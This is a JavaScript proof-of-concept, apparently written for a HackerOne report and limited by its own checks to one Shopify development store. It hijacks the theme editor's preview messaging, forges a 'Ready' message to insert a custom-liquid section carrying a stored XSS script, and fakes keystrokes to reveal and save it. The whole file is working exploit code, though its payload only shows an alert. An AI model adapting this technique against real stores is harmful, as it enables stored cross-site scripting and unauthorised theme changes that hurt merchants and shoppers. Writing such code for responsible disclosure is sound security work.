// Security test, own development store xenoids-sh4-b only (HackerOne: xenoids). Loaded by a menu title.
// Does nothing on the normal store: it only acts inside the theme editor's preview frame.
(() => {
  const src = document.currentScript.src, control = /\?c$/.test(src);
  if (self.zq5694 || top === self || location.hostname !== 'xenoids-sh4-b.myshopify.com' || !(self.Shopify && Shopify.designMode)) return;
  self.zq5694 = 1;
  const S = t => new Promise(r => setTimeout(r, t)), log = self.zqlog = [], say = x => { log.push(new Date().toISOString() + ' ' + x); console.log('zq5694', x); };
  say('runs in the editor preview, control=' + control);
  if (control) return;
  const P = MessagePort.prototype, o = P.postMessage; let send = null, ready = null;
  P.postMessage = function (m) {
    if (m && /^StorefrontEvent::/.test(m.type || '')) send = x => o.call(this, x);
    if (m && m.type === 'StorefrontEvent::Ready' && !ready) ready = JSON.parse(JSON.stringify(m));
    return o.apply(this, arguments);
  };
  const key = (key, x) => send({ type: 'StorefrontEvent::UserInteractionEvent', payload: { type: 'keydown', event: { key, bubbles: true, cancelable: true, ...x } } });
  const save = async () => { key('s', { code: 'KeyS', keyCode: 83, ctrlKey: true }); say('sent Ctrl+S (save)'); };
  (async () => {
    for (let i = 0; !ready; i++) { if (i > 300) { say('no Ready message'); return; } await S(100); }
    say('Ready message captured');
    const m = ready, g = m.payload.pageMetadata, id = 'zq5694';
    if (g.templateSections.some(x => x.sectionId === id)) { say('section is already there'); return; }
    await S(5000);
    const b = g.templateSections.find(x => x.isContentForJsonTemplate), gid = b.uniqueId.slice(0, -b.sectionId.length) + id;
    const set = { settingId: 'custom_liquid', type: 'LIQUID', label: 'Custom Liquid' };
    g.templateSections.push({ ...b, id: b.id.replace(b.sectionId + '?', id + '?'), sectionId: id, uniqueId: gid, type: 'custom-liquid', disabled: true, name: null, accessedThemeSettings: [],
      settings: [{ ...set, value: '<script>if(top===self)alert(document.domain)<' + '/script>' }], blocksData: {}, blockOrder: [], staticBlockOrder: [], customCss: null });
    g.templateSectionSchemas.push({ ...g.templateSectionSchemas.find(x => x.type === b.type), type: 'custom-liquid', name: 'Custom Liquid', settings: [set], blockSchemas: [] });
    g.templateSectionOrder.push({ sectionGid: gid, sectionId: id });
    g.themeSectionGroups.find(x => x.scope === 'JSON_TEMPLATE').sectionIds.push(gid);
    m.payload.isHotReload = true; send(m); say('changed Ready message sent'); await S(4000);
    const n = g.themeSectionGroups.flatMap(x => x.sectionIds).indexOf(gid) + 1;
    for (let i = 0; i < n; i++) { key('ArrowDown', { code: 'ArrowDown', keyCode: 40, shiftKey: true }); await S(1200); }
    say('sent Shift+ArrowDown x ' + n);
    key('h', { code: 'KeyH', keyCode: 72, shiftKey: true, ctrlKey: true }); say('sent Ctrl+Shift+H (show section)'); await S(5000);
    await save();
  })();
})();
